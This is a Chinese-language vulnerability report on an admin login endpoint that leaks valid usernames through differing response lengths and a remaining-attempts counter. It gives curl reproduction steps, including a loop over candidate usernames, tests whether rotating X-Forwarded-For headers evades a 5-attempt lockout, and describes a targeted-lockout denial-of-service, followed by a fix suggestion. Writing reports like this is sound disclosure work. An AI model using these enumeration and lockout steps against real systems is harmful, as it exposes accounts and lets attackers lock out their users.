# 8520 /api/admin/login 剩余尝试次数长度差分用户名 oracle

## 0. 一句话
自研临时邮箱/收件任务系统的后台登录接口对真实用户与不存在用户返回不同长度的 401：真实 `admin` → `109B`，`error.message` 尾部带「还可尝试 1 次」；任意不存在用户名 → `88B`，无计数。文案本身统一为「用户名或密码错误」，**唯一判据是 Content-Length 与计数串**。账号 5 次失败后 429 `ACCOUNT_LOCKED`（15 分钟），锁定按账号计，XFF 轮换无效。

## 1. 前置条件
- `http://<host>:8520`（Next.js 前端 + JSON API；成功信封 `{"ok":true,...}`，失败信封 `{"ok":false,"error":{"code":...,"message":...}}`）。
- 零 Cookie / 零 Authorization；`curl -sS --noproxy '*'` 直连；串行 ≥1.2s。
- 登录页 chunk：`/_next/static/chunks/app/login/page-<hash>.js`（从 `/login` HTML 的 script src 取），可确认 `/api/admin/login` 与字段名。

## 2. 复现步骤

### 步骤 0：定位接口
```bash
T='http://<host>:8520'
curl -sS --noproxy '*' "$T/login" -o login.html
grep -oE '/_next/static/chunks/app/login/page-[0-9a-f]+\.js' login.html | head -1
# 下载该 chunk：grep -nE 'admin/login|username|password'
```

### 步骤 1：真实用户基线（只发 1 发，避免触发锁定）
```bash
curl -sS --noproxy '*' -X POST "$T/api/admin/login" -H 'Content-Type: application/json' \
  --data-binary '{"username":"admin","password":"zz_wrong_9f3a"}' \
  -w '\n[http=%{http_code} %{size_download}B]\n'
```
期望 `401` / **109B**：
```json
{"ok":false,"error":{"code":"INVALID_CREDENTIALS","message":"用户名或密码错误，还可尝试 1 次"}}
```

### 步骤 2：不存在用户对照（≥3 个名字，各 2 发）
```bash
for u in administrator zoho root test nerver kiro shopify operator manager zoho_admin zz_no_such_9f3a; do
  curl -sS --noproxy '*' -X POST "$T/api/admin/login" -H 'Content-Type: application/json' \
    --data-binary "{\"username\":\"$u\",\"password\":\"zz_wrong_9f3a\"}" \
    -w " $u [%{http_code} %{size_download}B]\n"
  sleep 1.2
done
```
期望全部 `401` / **88B**，`{"ok":false,"error":{"code":"INVALID_CREDENTIALS","message":"用户名或密码错误"}}`，无「还可尝试 N 次」。6 次重复稳定。

### 步骤 3：锁定边界
对同一真实账号继续失败至第 5 次 → `429` + `error.code=ACCOUNT_LOCKED`，message「…请 15 分钟后重试」。随后轮换 `X-Forwarded-For` / `X-Real-IP` 重放 → 仍 429，倒计时 15→13 分钟 → 锁定键为账号。

## 3. 判据
1. 真实用户名 → 401 / 109B，message 含「还可尝试 N 次」；
2. 不存在用户名 → 401 / 88B，message 无计数；
3. 同一输入 ≥3 次结果稳定（排除随机文案）；
4. 全程零凭据。

> 注意：不能只看 message 主文案——两分支主文案完全相同，必须看 **Content-Length 与尾部计数串**。只看文案会误判为「统一响应、无枚举」。

## 4. 影响
零凭据枚举后台有效用户名（`admin` 已确认存在），并顺带探测每个账号剩余尝试次数；配合 5 次锁定可对已知账号做 15 分钟锁定的定向 DoS。

## 5. 常见失败原因
- 两分支都 88B：服务端已把计数移到响应头或改为统一长度 → 改看 `Retry-After`/响应时间，或判为已修复。
- 两分支都带计数：不存在用户也建了假计数，属等价化处理，不能枚举。
- 一发就 429：该账号已被他人打过，换一个自建测试用户名重做阴性对照。
- 轮换 XFF 后 429 消失：锁定实际按 IP，防护更弱但判据需改写（先记录基线 IP）。
- 109/88 差值消失但状态码仍 401：内容被 WAF 改写，`--noproxy '*'` 直连复核。

## 6. 修复建议
真实/不存在用户返回完全同构的响应（同长度、同文案、同计数行为），或统一改为「验证码 + 延迟」；锁定时间不要暴露给客户端。